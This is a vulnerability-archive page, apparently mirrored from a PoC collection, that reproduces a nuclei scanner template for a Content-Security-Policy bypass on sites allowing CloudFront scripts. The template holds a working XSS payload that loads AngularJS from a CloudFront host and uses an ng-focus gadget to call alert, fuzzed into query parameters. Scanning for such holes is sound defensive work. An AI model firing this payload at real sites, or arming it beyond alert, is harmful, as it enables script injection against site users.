---
title: 'cloudfront-csp-bypass: Content-Security-Policy Bypass - CloudFront'
cve: ''
severity: 中危
type: ''
vendor: ''
product: cloudfront
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cloudfront-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/rIr8zCRPI1ZDGYufntJ2wXLbIzf8_mnaND1sS7twO5x9kpVfTgzpk2-A38g4t6sjhFeTtoz0dmNyfi6IlMOa7MSyzVoEBM-lxXe_jtf5BbM
references:
- https://s4e.io/tools/cloudfront-content-security-policy-bypass-scanner
- https://medium.com/@n45ht/xss-bypass-cloudfront-waf-9d0c8a12dc33
- https://infosecwriteups.com/reflected-xss-vulnerability-bypassing-amazon-cloudfront-via-safari-browser-5416b5b64be2
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://coopergyoung.com/how-to-bypass-cloudfront-aws-waf-and-pop-blind-xss/
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
---

# cloudfront-csp-bypass: Content-Security-Policy Bypass - CloudFront

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rIr8zCRPI1ZDGYufntJ2wXLbIzf8_mnaND1sS7twO5x9kpVfTgzpk2-A38g4t6sjhFeTtoz0dmNyfi6IlMOa7MSyzVoEBM-lxXe_jtf5BbM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：cloudfront
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: cloudfront-csp-bypass

info:
  name: Content-Security-Policy Bypass - CloudFront
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,cloudfront,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "cloudfront.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: cloudfront_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://d1xrp9zhb3ks3c.cloudfront.net/web/changessalon/node_modules/angular/angular.min.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "cloudfront_csp_xss == true"
# digest: 490a0046304402201dd8434d3ce4550f0eea595a40afbbe2d16d9a5d846c094b1f12347a12e3ef7e02204cd0a5bf484cf1cda4766f0cc907784b92bc67fbd2de221d2dea967b5ea7ecd4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cloudfront-csp-bypass-content-security-policy-bypass-cloudfront.yaml`](../../pocs/2025/2025_cloudfront-csp-bypass-content-security-policy-bypass-cloudfront.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cloudfront-csp-bypass.yaml
- https://s4e.io/tools/cloudfront-content-security-policy-bypass-scanner
- https://medium.com/@n45ht/xss-bypass-cloudfront-waf-9d0c8a12dc33
- https://infosecwriteups.com/reflected-xss-vulnerability-bypassing-amazon-cloudfront-via-safari-browser-5416b5b64be2
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://coopergyoung.com/how-to-bypass-cloudfront-aws-waf-and-pop-blind-xss/
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
